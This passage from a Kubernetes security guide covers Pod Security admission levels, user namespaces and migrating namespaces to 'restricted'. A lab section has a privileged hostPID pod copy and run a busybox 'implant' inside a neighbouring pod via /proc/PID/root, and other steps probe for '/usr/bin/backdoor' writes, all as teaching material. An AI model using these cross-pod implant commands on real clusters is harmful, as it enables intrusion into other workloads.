Seccomp: 2
```

The write to `/usr/bin` is refused because the root filesystem is read-only.
The copy into `/tmp` succeeds, and the copied busybox runs as UID 65532. The
read-out confirms the other fields: the capability set is empty, `NoNewPrivs`
is `1` from `allowPrivilegeEscalation: false`, and `Seccomp` is `2`, meaning a
filter is loaded from `RuntimeDefault`.

Now the neighbour, still in the privileged namespace, attacks the hardened
victim:

```sh
kubectl exec -n p05-02-attack escape-node -- sh -c '
VPID=$(ps -o pid,args | awk "\$2==\"sleep\" && \$3==\"1800\" {print \$1}")
set -- $VPID
[ $# = 1 ] || { echo "victim not unique: $VPID"; exit 1; }
echo "victim pid $VPID"
cp /bin/busybox /proc/$VPID/root/usr/bin/implant && echo "copied to /usr/bin/implant"'
kubectl exec -n p05-02-attack escape-node -- sh -c '
VPID=$(ps -o pid,args | awk "\$2==\"sleep\" && \$3==\"1800\" {print \$1}")
set -- $VPID
[ $# = 1 ] || { echo "victim not unique: $VPID"; exit 1; }
echo "victim pid $VPID"
cp /bin/busybox /proc/$VPID/root/tmp/id && echo "copied to /tmp/id"'
kubectl exec -n p05-02-restricted victim -- /tmp/id
```

<!-- gate: output -->

```
victim pid 868993
cp: can't create '/proc/868993/root/usr/bin/implant': Read-only file system
command terminated with exit code 1
# ...
victim pid 868993
copied to /tmp/id
# ...
uid=65532 gid=65532 groups=65532
```

The one write the neighbour tried into a system path failed: its `cp` into
`/usr/bin` returned `Read-only file system`. The lab tried no other write into
the victim's system paths, and it made no capability, setuid or syscall test
from inside the victim, so this chapter claims none of those. The same
neighbour copied busybox into the victim's `/tmp`, and the copy ran there as
UID 65532. `/tmp` is an `emptyDir`, so it is writable and executable, and a
read-only root filesystem does not stop a binary copied there. The lab found no
baseline field that stops execution from an `emptyDir`, so this chapter claims
none. Detecting a binary that runs from `/tmp` belongs to
[05.08](08-audit-detection-and-incident-response.md).

The victim's fields do not contain a privileged neighbour. The neighbour runs
as root with the full capability set, and `nsenter -t 1 -m` above shows it
reaches the node's mount namespace, so nothing in the victim's
`securityContext` limits what it does to the victim's filesystem. What stopped
the one refused write was the victim's read-only root. The control that
matters is that no namespace admits a Pod with both `hostPID` and privilege.
That means `restricted` in every namespace that could hold one, and RBAC that
limits who can create Pods in a privileged namespace
([ch.01](01-authn-authz-rbac.md)). A label on `p05-02-restricted` governs only
Pods created in that namespace, and the neighbour was created in
`p05-02-attack`, which admits privilege. The refusals above show the first
half in one namespace.

### User namespaces: an observed failure {#user-namespaces}

User namespaces are the deeper fix for "root in the container is root on the
node". With `hostUsers: false` the kubelet maps the Pod's UIDs to node UIDs
that no other Pod on the node shares. Root inside then has no privilege on the
host. Without the field, the mapping is the identity. The hardened victim shows
the before state:

```sh
kubectl exec -n p05-02-restricted victim -- cat /proc/self/uid_map | awk '{$1=$1;print}'
```

<!-- gate: output -->

```
0 0 4294967295
```

Container UID 0 is node UID 0 across the whole range. The probe below is the
hardened victim with `hostUsers: false`, and nothing else changed. It carries
the full baseline, including its `emptyDir` for `/tmp`:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: userns-probe
  namespace: p05-02-restricted
spec:
  hostUsers: false
  serviceAccountName: victim-sa
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 65532
    runAsGroup: 65532
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: app
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "1800"]
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
      resources:
        requests:
          cpu: 10m
          memory: 16Mi
        limits:
          memory: 32Mi
      volumeMounts:
        - name: tmp
          mountPath: /tmp
  volumes:
    - name: tmp
      emptyDir: {}
```

Save it as `userns-probe.yaml`.

```sh
kubectl apply -f userns-probe.yaml
kubectl wait --for=condition=Ready pod/userns-probe -n p05-02-restricted --timeout=60s
kubectl get events -n p05-02-restricted --field-selector involvedObject.name=userns-probe --sort-by=.lastTimestamp | tail -2
```

<!-- gate: output -->

```
pod/userns-probe created
# ...
error: timed out waiting for the condition on pods/userns-probe
# ...
28s         Warning   FailedCreatePodSandBox   pod/userns-probe   Failed to create pod sandbox: rpc error: code = Unknown desc = failed to start sandbox "1ec1897fb7dc4140f53d3ffcb0cdea23664aebaab3a724216daf19deaf3127d0": failed to create containerd task: failed to create shim task: OCI runtime create failed: runc create failed: unable to start container process: error during container init: error mounting "sysfs" to rootfs at "/sys": mount src=sysfs, dst=/sys, dstFd=/proc/thread-self/fd/11, flags=MS_RDONLY|MS_NOSUID|MS_NODEV|MS_NOEXEC: operation not permitted
12s         Warning   FailedCreatePodSandBox   pod/userns-probe   Failed to create pod sandbox: rpc error: code = Unknown desc = failed to start sandbox "500d252cb2bab574b62239661fff8c05c21b2e837a8b12f7d54c0dff5aae8c50": failed to create containerd task: failed to create shim task: OCI runtime create failed: runc create failed: unable to start container process: error during container init: error mounting "sysfs" to rootfs at "/sys": mount src=sysfs, dst=/sys, dstFd=/proc/thread-self/fd/11, flags=MS_RDONLY|MS_NOSUID|MS_NODEV|MS_NOEXEC: operation not permitted
```

The API server admitted the Pod, so `restricted` raised no objection to
`hostUsers: false`. The sandbox failed while containerd mounted `sysfs` inside
the new user namespace, which the kernel refused with `operation not permitted`.
The lab did not trace
that refusal further, so this chapter names no cause. The
[user namespaces page](https://kubernetes.io/docs/concepts/workloads/pods/user-namespaces/)
requires Linux 6.3 or later, runc 1.2 or later and containerd 2.0 or later, and
idmap support on the filesystems the node's pod directory and the Pod's volumes
use. The node meets the three version minimums: kernel 7.0.0, runc 1.4.3 and
containerd 2.3.4. The filesystem requirement was not checked in this run.

The page also marks the feature stable since Kubernetes v1.36. Stable is not the
same as working on this node, and the guide keeps `hostUsers` out of the
baseline until a run on kind passes on both Linux and macOS hosts. This run is
Linux only, and it failed.

### Baseline and restricted, one namespace each

`p05-02-baseline` enforces `baseline` and warns on `restricted`. A default Pod
in it shows the difference between the two lists. Save it as
`victim-baseline.yaml`:

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: a default Pod in a baseline namespace, which restricted only warns about. Lab cluster only.
apiVersion: v1
kind: Pod
metadata:
  name: victim
  namespace: p05-02-baseline
spec:
  containers:
    - name: app
      image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
      command: ["sleep", "3600"]
```

Save it as `victim-baseline.yaml`.

```sh
kubectl apply -f victim-baseline.yaml
kubectl wait --for=condition=Ready pod/victim -n p05-02-baseline --timeout=120s
sed 's/namespace: p05-02-attack/namespace: p05-02-baseline/' escape-hostpid.yaml | kubectl apply --dry-run=server -f -
sed 's/namespace: p05-02-attack/namespace: p05-02-baseline/' escape-hostpath.yaml | kubectl apply --dry-run=server -f -
```

<!-- gate: output -->

```
Warning: would violate PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "app" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "app" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "app" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "app" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
pod/victim created
# ...
pod/victim condition met
# ...
Error from server (Forbidden): error when creating "STDIN": pods "escape-hostpid" is forbidden: violates PodSecurity "baseline:latest": host namespaces (hostPID=true)
# ...
Error from server (Forbidden): error when creating "STDIN": pods "escape-hostpath" is forbidden: violates PodSecurity "baseline:latest": hostPath volumes (volume "nodefs")
```

The Pod with no `securityContext` is admitted, because `baseline` does not
require one. The `warn` label returns the `restricted` list as a client
warning, and the Pod is created anyway. The two dry runs show what `baseline`
refuses: the `hostPID` Pod is refused for host namespaces alone, and the
`hostPath` Pod is refused for its volume alone. Neither message mentions
`runAsNonRoot`, `seccompProfile` or the capability drop, because `baseline`
does not require them. That is the difference between the two lists. A
migration uses it: put the namespace at `warn` for `restricted`, read the
warnings, fix each workload, then move `enforce` to `restricted`.

### The Bookstore under restricted

The Bookstore's `bookstore` namespace enforces `restricted`
([`00-namespace.yaml`](../examples/bookstore/raw-manifests/00-namespace.yaml)).
Its workloads carry the baseline. The check reads warnings, because `enforce`
is not applied to a Deployment, only to the Pods it creates, while `audit` and
`warn` are applied to the Deployment itself. So the lab first proves that the
labels produce a warning, with two controls. A Deployment with no
`securityContext` in a labelled namespace must print a `Warning:`, and the same
Deployment in the unlabelled namespace must print nothing:

```sh
kubectl create deployment unhardened --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --dry-run=server -n p05-02-bookstore -- sleep 3600
kubectl create deployment unhardened --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --dry-run=server -n p05-02-unlabelled -- sleep 3600
```

<!-- gate: output -->

```
Warning: would violate PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "busybox" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "busybox" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "busybox" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "busybox" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
deployment.apps/unhardened created (server dry run)
# ...
deployment.apps/unhardened created (server dry run)
```

The labelled namespace prints the warning, and the unlabelled one prints
nothing but the object line. A clean dry run in a namespace with no labels
means nothing. That holds on the stock cluster the lab ran on. On the cluster
[00.07](../00-foundations/07-local-cluster-setup.md) builds, the unlabelled
namespace takes the `restricted` default and prints the same warning. The
transcript of that chapter's lab, `evidence/00-07.txt`, records this dry run
on that cluster.

Next, the Bookstore's ServiceAccounts go into the lab namespace, so the Pods
that name them can be admitted. Then the loop checks every workload manifest in
`raw-manifests/` that creates Pods. The loop finds them by kind, so a file added
later is covered:

```sh
sed 's/namespace: bookstore/namespace: p05-02-bookstore/' examples/bookstore/raw-manifests/05-serviceaccounts-rbac.yaml | kubectl apply -f -
for f in $(grep -lE '^kind: (Pod|Deployment|StatefulSet|DaemonSet|Job|CronJob)( |$)' examples/bookstore/raw-manifests/*.yaml); do
  sed 's/namespace: bookstore/namespace: p05-02-bookstore/' "$f" |
    kubectl apply -n p05-02-bookstore --dry-run=server -f -
done
```

<!-- gate: output -->

```
serviceaccount/catalog-sa created
serviceaccount/storefront-sa created
serviceaccount/orders-sa created
serviceaccount/payments-worker-sa created
serviceaccount/postgres-sa created
serviceaccount/redis-sa created
serviceaccount/rabbitmq-sa created
serviceaccount/migrate-sa created
role.rbac.authorization.k8s.io/catalog-config-reader created
rolebinding.rbac.authorization.k8s.io/catalog-config-reader-binding created
# ...
pod/catalog created (server dry run)
pod/catalog created (server dry run)
deployment.apps/catalog created (server dry run)
deployment.apps/storefront created (server dry run)
deployment.apps/redis created (server dry run)
deployment.apps/rabbitmq created (server dry run)
deployment.apps/orders created (server dry run)
deployment.apps/payments-worker created (server dry run)
service/postgres created (server dry run)
statefulset.apps/postgres created (server dry run)
job.batch/db-migrate created (server dry run)
cronjob.batch/cleanup created (server dry run)
service/catalog created (server dry run)
deployment.apps/catalog-stable created (server dry run)
deployment.apps/catalog-canary created (server dry run)
```

Each workload object reports `created (server dry run)` with no `Warning:`
line. The two `pod/catalog` lines are the standalone Pods in `01-` and `02-`,
which name no namespace in their files. A dry run is not a boot test, though,
and PSA does not check whether an image starts. This lab starts the three stock
data images from their own manifests. It does not start the Go services or the
storefront, so their boot is not shown. The rollout below is the check for the
data tier:

```sh
for f in 16-db-credentials 35-priorityclasses 12-redis 13-rabbitmq 20-postgres-statefulset; do
  sed 's/namespace: bookstore/namespace: p05-02-bookstore/' examples/bookstore/raw-manifests/$f.yaml | kubectl apply -f -
done
kubectl rollout status -n p05-02-bookstore deployment/redis --timeout=180s
kubectl rollout status -n p05-02-bookstore deployment/rabbitmq --timeout=300s
kubectl rollout status -n p05-02-bookstore statefulset/postgres --timeout=180s
for w in deployment/redis deployment/rabbitmq statefulset/postgres; do
  kubectl exec -n p05-02-bookstore $w -- sh -c 'id; touch /usr/bin/backdoor || true'
done
```

<!-- gate: output -->

```
Waiting for deployment "redis" rollout to finish: 0 of 1 updated replicas are available...
deployment "redis" successfully rolled out
# ...
Waiting for deployment "rabbitmq" rollout to finish: 0 of 1 updated replicas are available...
deployment "rabbitmq" successfully rolled out
# ...
NAME                        READY   RESTARTS
rabbitmq-64d9d7659b-r4q2c   true    0
# ...
Server startup complete; 5 plugins started
Time to start RabbitMQ: 47061 ms
# ...
partitioned roll out complete: 1 new pods have been updated...
# ...
uid=999(redis) gid=999(redis) groups=999(redis)
touch: cannot touch '/usr/bin/backdoor': Read-only file system
# ...
uid=999(rabbitmq) gid=999(rabbitmq) groups=999(rabbitmq)
touch: cannot touch '/usr/bin/backdoor': Read-only file system
# ...
uid=999(postgres) gid=999(postgres) groups=999(postgres),101(ssl-cert)
touch: cannot touch '/usr/bin/backdoor': Read-only file system
```

Redis, rabbitmq and postgres start as UID 999, not as root, inside a namespace
that enforces `restricted`, with a read-only root, and each refuses the write
into `/usr/bin`. Postgres sets `fsGroup: 999`, so its data volume is writable
by its own UID, and it mounts `emptyDir` for `/tmp`, as
[01.01](../01-core-workloads/01-pods.md#baseline-read-only-root) describes.
Those fields are there so the image boots. The `restricted` verdict does not
depend on them.

rabbitmq reaches Ready as UID 999 with the same read-only root. The
`Time to start RabbitMQ` line in the output is the boot time the lab recorded,
and the startup probe in the manifest holds the liveness probe off until the
port opens.

**Check your work.** From the repository root, `make lab-check CH=05.02` tells
you which points of this lab are done and which are not yet. Run it before the
clean-up, which removes what it reads. It covers the attacks, the hardened
victim and the Bookstore under `restricted`, not the two recordings after the
clean-up. The point about the Pod Security levels already passes once the
namespaces are labelled.

### Clean up

Delete the five namespaces. This removes every Pod, Deployment and Job the lab
created. Namespace deletion can take longer than the wait. The script's exit
status reports a timeout if it does, and a later check shows whether the
namespaces are gone:

```sh
kubectl delete namespace p05-02-attack p05-02-baseline p05-02-restricted p05-02-bookstore p05-02-unlabelled --wait=true --timeout=300s
```

<!-- gate: output -->

```
namespace "p05-02-attack" deleted
namespace "p05-02-baseline" deleted
namespace "p05-02-restricted" deleted
namespace "p05-02-bookstore" deleted
namespace "p05-02-unlabelled" deleted
```

### Migrating a namespace to restricted

The two subsections that follow were recorded later than the lab above, in a
separate run on a runner, with their own namespaces and their
own kind cluster. They share no state with the five namespaces above. The
transcript numbers their steps 12a to 12p, after the cleanup step above, which
is the twelfth. Step 12a only downloads and checks the kind binary, and step
12i only deletes the namespaces of part one, so neither is quoted.

This is the playbook for a namespace that already runs workloads and enforces
`baseline`, or nothing. The Kubernetes page on
[migrating from PodSecurityPolicy](https://kubernetes.io/docs/tasks/configure-pod-container/migrate-from-psp/)
aims to minimize both the risk of a production outage and the risk of a
security gap. Its tools are a dry run of the new level, then `audit` and
`warn` mode for what the dry run cannot see, then enforce. The order here is
five steps: dry run, warn and audit, fix, enforce with a pinned version, and
a check that the pin matters. Each is a command and its recorded output.

**Setup (12b).** The namespace `p05-02-legacy` enforces, audits and warns at
`baseline`. It holds four workloads. `legacy-web` sets no `securityContext`.
`legacy-api` is half hardened: it is non-root and sets a seccomp profile, but
sets neither `allowPrivilegeEscalation` nor `capabilities`. `legacy-nightly` is
a CronJob with no `securityContext`, and it never fires during the lab. These
three are in `legacy.yaml`, which is insecure on purpose: `baseline` admits all
three, and `restricted` refuses all three. The fourth, `legacy-ok`, already
carries the [baseline](../01-core-workloads/01-pods.md#baseline). The
namespace has an entry in the exceptions registry at `baseline`, for this
chapter, because the lab raises it to `restricted` before it deletes it.

<!-- gate: insecure-on-purpose -->

```yaml
# INSECURE ON PURPOSE: three workloads written before the namespace had a restricted label, one of them a CronJob that never fires in this lab. Lab cluster only.
apiVersion: apps/v1
kind: Deployment
metadata:
  name: legacy-web
  namespace: p05-02-legacy
spec:
  replicas: 1
  selector:
    matchLabels:
      app: legacy-web
  template:
    metadata:
      labels:
        app: legacy-web
    spec:
      terminationGracePeriodSeconds: 1
      containers:
        - name: app
          image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
          command: ["sleep", "3600"]
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: legacy-api
  namespace: p05-02-legacy
spec:
  replicas: 1
  selector:
    matchLabels:
      app: legacy-api
  template:
    metadata:
      labels:
        app: legacy-api
    spec:
      terminationGracePeriodSeconds: 1
      securityContext:
        runAsNonRoot: true
        runAsUser: 65532
        seccompProfile:
          type: RuntimeDefault
      containers:
        - name: app
          image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
          command: ["sleep", "3600"]
---
apiVersion: batch/v1
kind: CronJob
metadata:
  name: legacy-nightly
  namespace: p05-02-legacy
spec:
  schedule: "0 3 * * *"
  jobTemplate:
    spec:
      template:
        metadata:
          labels:
            app: legacy-nightly
        spec:
          restartPolicy: OnFailure
          containers:
            - name: app
              image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
              command: ["true"]
```

`legacy-ok.yaml` is the baseline in full, as a Deployment. The lab fixes the
other three workloads into the same shape. `terminationGracePeriodSeconds: 1`
is only there so that the lab's teardown is quick.

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: legacy-ok
  namespace: p05-02-legacy
spec:
  replicas: 1
  selector:
    matchLabels:
      app: legacy-ok
  template:
    metadata:
      labels:
        app: legacy-ok
    spec:
      serviceAccountName: legacy-sa
      automountServiceAccountToken: false
      terminationGracePeriodSeconds: 1
      securityContext:
        runAsNonRoot: true
        runAsUser: 65532
        runAsGroup: 65532
        seccompProfile:
          type: RuntimeDefault
      containers:
        - name: app
          image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
          command: ["sleep", "3600"]
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          resources:
            requests: {cpu: 10m, memory: 8Mi}
            limits: {memory: 16Mi}
          volumeMounts:
            - name: tmp
              mountPath: /tmp
      volumes:
        - name: tmp
          emptyDir: {}
```

Save both files in one directory and run the setup from there. The legacy Pods
use the namespace's `default` ServiceAccount, so the script waits for it to
exist between the second command and the apply, as the
[lab header](#lab-header) describes.

```sh
kubectl create namespace p05-02-legacy
kubectl label namespace p05-02-legacy pod-security.kubernetes.io/enforce=baseline pod-security.kubernetes.io/audit=baseline pod-security.kubernetes.io/warn=baseline
kubectl create serviceaccount legacy-sa -n p05-02-legacy
kubectl apply -f legacy.yaml -f legacy-ok.yaml
kubectl rollout status deployment/legacy-web deployment/legacy-api deployment/legacy-ok -n p05-02-legacy --timeout=180s
kubectl get pods -n p05-02-legacy -o custom-columns=NAME:.metadata.name,READY:.status.containerStatuses[0].ready,UID:.spec.securityContext.runAsUser
```

<!-- gate: output -->

```
namespace/p05-02-legacy created
# ...
namespace/p05-02-legacy labeled
# ...
serviceaccount/legacy-sa created
# ...
deployment.apps/legacy-web created
deployment.apps/legacy-api created
cronjob.batch/legacy-nightly created
deployment.apps/legacy-ok created
# ...
Waiting for deployment "legacy-web" rollout to finish: 0 of 1 updated replicas are available...
deployment "legacy-web" successfully rolled out
Waiting for deployment "legacy-api" rollout to finish: 0 of 1 updated replicas are available...
deployment "legacy-api" successfully rolled out
Waiting for deployment "legacy-ok" rollout to finish: 0 of 1 updated replicas are available...
deployment "legacy-ok" successfully rolled out
# ...
NAME                          READY   UID
legacy-api-568858cdbf-pgjlf   true    65532
legacy-ok-fd785589b-2nnv2     true    65532
legacy-web-dcbb9ffdd-jchfm    true    <none>
```

All four are admitted, and `baseline` draws no warning. `legacy-web` sets no
`runAsUser`, so its UID column reads `<none>`. Pod names carry a random
suffix, so yours will differ.

**1. Dry run the target level (12c).** Ask the API server what
`enforce=restricted` would do, without setting it. A server dry run still
runs the checks, and it evaluates the Pods that exist in the namespace
against the new level. It returns a warning for each Pod that would break
([enforce standards with namespace labels](https://kubernetes.io/docs/tasks/configure-pod-container/enforce-standards-namespace-labels/)).

```sh
kubectl label --dry-run=server --overwrite ns p05-02-legacy pod-security.kubernetes.io/enforce=restricted
kubectl get ns p05-02-legacy --show-labels | tr ',' '\n' | grep -c 'enforce=restricted'
```

<!-- gate: output -->

```
Warning: existing pods in namespace "p05-02-legacy" violate the new PodSecurity enforce level "restricted:latest"
Warning: legacy-api-568858cdbf-pgjlf: allowPrivilegeEscalation != false, unrestricted capabilities
Warning: legacy-web-dcbb9ffdd-jchfm: allowPrivilegeEscalation != false, unrestricted capabilities, runAsNonRoot != true, seccompProfile
namespace/p05-02-legacy labeled (server dry run)
# ...
0
```

The dry run names `legacy-web` with four reasons and `legacy-api` with two,
and it does not name `legacy-ok`, which already meets `restricted`. The
warning says `restricted:latest` because the command set no version. The
`grep -c` counts `enforce=restricted` in the labels afterwards and prints
`0`, so the dry run changed nothing.

The dry run reads Pods, so it cannot see a workload that has none. The
migration page says so: a level chosen from existing Pods "may miss workloads
that aren't currently running, such as CronJobs, scale-to-zero workloads, or
other workloads that haven't rolled out". `legacy-nightly` is one. The dry
run above said nothing about it.

**2. Warn and audit at restricted (12d).** Warn and audit are applied to the
workload objects as well as to Pods, and the migration page names audit as
the better tool for workloads that are not running. Set both at `restricted`,
at `latest`, so that the tightening in a later Kubernetes release shows up in
the warnings early. Then test what they see.

```sh
kubectl label --overwrite ns p05-02-legacy pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/warn-version=latest pod-security.kubernetes.io/audit=restricted pod-security.kubernetes.io/audit-version=latest
kubectl apply --dry-run=server -f legacy.yaml
kubectl patch deployment legacy-web -n p05-02-legacy --dry-run=server -p '{"spec":{"template":{"metadata":{"annotations":{"lab/touched":"1"}}}}}'
kubectl patch cronjob legacy-nightly -n p05-02-legacy --dry-run=server -p '{"spec":{"jobTemplate":{"spec":{"template":{"metadata":{"annotations":{"lab/touched":"1"}}}}}}}'
kubectl get pods -n p05-02-legacy -o custom-columns=NAME:.metadata.name,PHASE:.status.phase
```

<!-- gate: output -->

```
namespace/p05-02-legacy labeled
# ...
deployment.apps/legacy-web unchanged (server dry run)
deployment.apps/legacy-api unchanged (server dry run)
cronjob.batch/legacy-nightly unchanged (server dry run)
# ...
Warning: would violate PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "app" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "app" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "app" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "app" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
deployment.apps/legacy-web patched
# ...
Warning: would violate PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "app" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "app" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "app" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "app" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
cronjob.batch/legacy-nightly patched
# ...
NAME                          PHASE
legacy-api-568858cdbf-pgjlf   Running
legacy-ok-fd785589b-2nnv2     Running
legacy-web-dcbb9ffdd-jchfm    Running
```

The result is narrower than the labels suggest. Applying files that are
already applied prints only `unchanged` lines and no warning, but the reason
is in kubectl, not in Pod Security. `kubectl apply` computes the difference
between the file and the live object, and when it is empty it sends no request
at all, so no admission check runs. The annotation patch is a real write that
changes the Pod template. It reaches admission, and the workload's Pod
template is judged on that write. That draws the `restricted` warning, for the
Deployment and for the CronJob, though no Pod of the CronJob exists. The lab
does not test an update that leaves the template alone, so it shows nothing
about one. In practice a routine image bump changes the template, so it brings
the warning. The last command shows that no running Pod was touched.

Audit does the same judging but writes an annotation to the audit log
instead of a warning to the client
([Pod Security Admission](https://kubernetes.io/docs/concepts/security/pod-security-admission/)).
This cluster records no audit log, as the
[lab header](#lab-header) says, so the transcript shows warn only.

**3. Fix the workloads (12e).** Bring each workload to the baseline.
`fixed.yaml` holds three. The two Deployments, `legacy-web` and `legacy-api`,
are `legacy-ok.yaml` above with the name, the `app` label and the selector
changed, and they are not printed again. The CronJob carries the same Pod spec
one level deeper, under `jobTemplate.spec.template`, with
`restartPolicy: OnFailure` beside it:

```yaml
apiVersion: batch/v1
kind: CronJob
metadata:
  name: legacy-nightly
  namespace: p05-02-legacy
spec:
  schedule: "0 3 * * *"
  jobTemplate:
    spec:
      template:
        metadata:
          labels:
            app: legacy-nightly
        spec:
          serviceAccountName: legacy-sa
          automountServiceAccountToken: false
          terminationGracePeriodSeconds: 1
          securityContext:
            runAsNonRoot: true
            runAsUser: 65532
            runAsGroup: 65532
            seccompProfile:
              type: RuntimeDefault
          containers:
            - name: app
              image: busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662  # busybox:1.36
              command: ["sleep", "3600"]
              securityContext:
                allowPrivilegeEscalation: false
                readOnlyRootFilesystem: true
                capabilities:
                  drop: ["ALL"]
              resources:
                requests: {cpu: 10m, memory: 8Mi}
                limits: {memory: 16Mi}
              volumeMounts:
                - name: tmp
                  mountPath: /tmp
          volumes:
            - name: tmp
              emptyDir: {}
          restartPolicy: OnFailure
```

Dry run the apply first. It prints `configured` and no warning, because the
Pod templates now meet `restricted`. Then apply for real.

```sh
kubectl apply --dry-run=server -f fixed.yaml
kubectl apply -f fixed.yaml
kubectl rollout status deployment/legacy-web deployment/legacy-api -n p05-02-legacy --timeout=180s
kubectl get pods -n p05-02-legacy -o custom-columns=NAME:.metadata.name,READY:.status.containerStatuses[0].ready,UID:.spec.securityContext.runAsUser
```

<!-- gate: output -->

```
deployment.apps/legacy-web configured (server dry run)
deployment.apps/legacy-api configured (server dry run)
cronjob.batch/legacy-nightly configured (server dry run)
# ...
deployment.apps/legacy-web configured
deployment.apps/legacy-api configured
cronjob.batch/legacy-nightly configured
# ...
Waiting for deployment "legacy-web" rollout to finish: 1 old replicas are pending termination...
Waiting for deployment "legacy-web" rollout to finish: 1 old replicas are pending termination...
deployment "legacy-web" successfully rolled out
Waiting for deployment "legacy-api" rollout to finish: 1 old replicas are pending termination...
Waiting for deployment "legacy-api" rollout to finish: 1 old replicas are pending termination...
deployment "legacy-api" successfully rolled out
# ...
NAME                         READY   UID
legacy-api-84c746774-7cwh5   true    65532
legacy-ok-fd785589b-2nnv2    true    65532
legacy-web-75876978d-4h75w   true    65532
```

All three Deployments run as UID 65532. `legacy-ok` is not in `fixed.yaml`, so
it keeps its original Pod.

**4. Enforce, pinned (12f).** Dry run the enforce label once more, now with
`enforce-version` set to the cluster's minor, `v1.37`. It is clean, so set it
for real and list the labels.

```sh
kubectl label --dry-run=server --overwrite ns p05-02-legacy pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=v1.37
kubectl label --overwrite ns p05-02-legacy pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=v1.37
kubectl get ns p05-02-legacy --show-labels | tr ',' '\n' | grep pod-security
```

<!-- gate: output -->

```
namespace/p05-02-legacy labeled (server dry run)
# ...
namespace/p05-02-legacy labeled
# ...
pod-security.kubernetes.io/audit-version=latest
pod-security.kubernetes.io/audit=restricted
pod-security.kubernetes.io/enforce-version=v1.37
pod-security.kubernetes.io/enforce=restricted
pod-security.kubernetes.io/warn-version=latest
pod-security.kubernetes.io/warn=restricted
```

Six labels. Only `enforce` is pinned. Audit and warn stay at `latest` on
purpose: when an upgrade tightens `restricted`, the new rule shows up as a
warning on the next change to a workload, before any enforce decision moves.
The next step shows why the pin is needed.

**5. Why the pin matters (12g).** The same label value means different rules
in different versions. The lab creates `p05-02-oldver` at `restricted:v1.18`
in all three modes, and dry runs one Pod into it and into `p05-02-legacy`,
which is at `restricted:v1.37`. The Pod, `semi`, is insecure on purpose. It is
non-root and sets `allowPrivilegeEscalation: false`, and it sets no seccomp
profile and drops no capabilities. Its Pod fields are these, and the rest of
`semi-pod.yaml` is a Pod named `semi` with the same pinned image as above and
`sleep 3600` as its command (the script writes it in full):

```yaml
spec:
  securityContext:
    runAsNonRoot: true
    runAsUser: 65532
  containers:
    - name: app
      securityContext:
        allowPrivilegeEscalation: false
```

```sh
kubectl create namespace p05-02-oldver
kubectl label namespace p05-02-oldver pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=v1.18 pod-security.kubernetes.io/audit=restricted pod-security.kubernetes.io/audit-version=v1.18 pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/warn-version=v1.18
kubectl apply --dry-run=server -n p05-02-oldver -f semi-pod.yaml
kubectl apply --dry-run=server -n p05-02-legacy -f semi-pod.yaml
```

<!-- gate: output -->

```
namespace/p05-02-oldver created
# ...
namespace/p05-02-oldver labeled
# ...
pod/semi created (server dry run)
# ...
Error from server (Forbidden): error when creating "semi-pod.yaml": pods "semi" is forbidden: violates PodSecurity "restricted:v1.37": unrestricted capabilities (container "app" must set securityContext.capabilities.drop=["ALL"]), seccompProfile (pod or container "app" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
```

`restricted:v1.18` admits the Pod, and `restricted:v1.37` refuses it for two
reasons, capabilities and seccomp. The
[Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
page dates those rules: the seccomp requirement arrived in v1.19 and the
capabilities requirement in v1.22. Under `latest`, a Kubernetes upgrade that
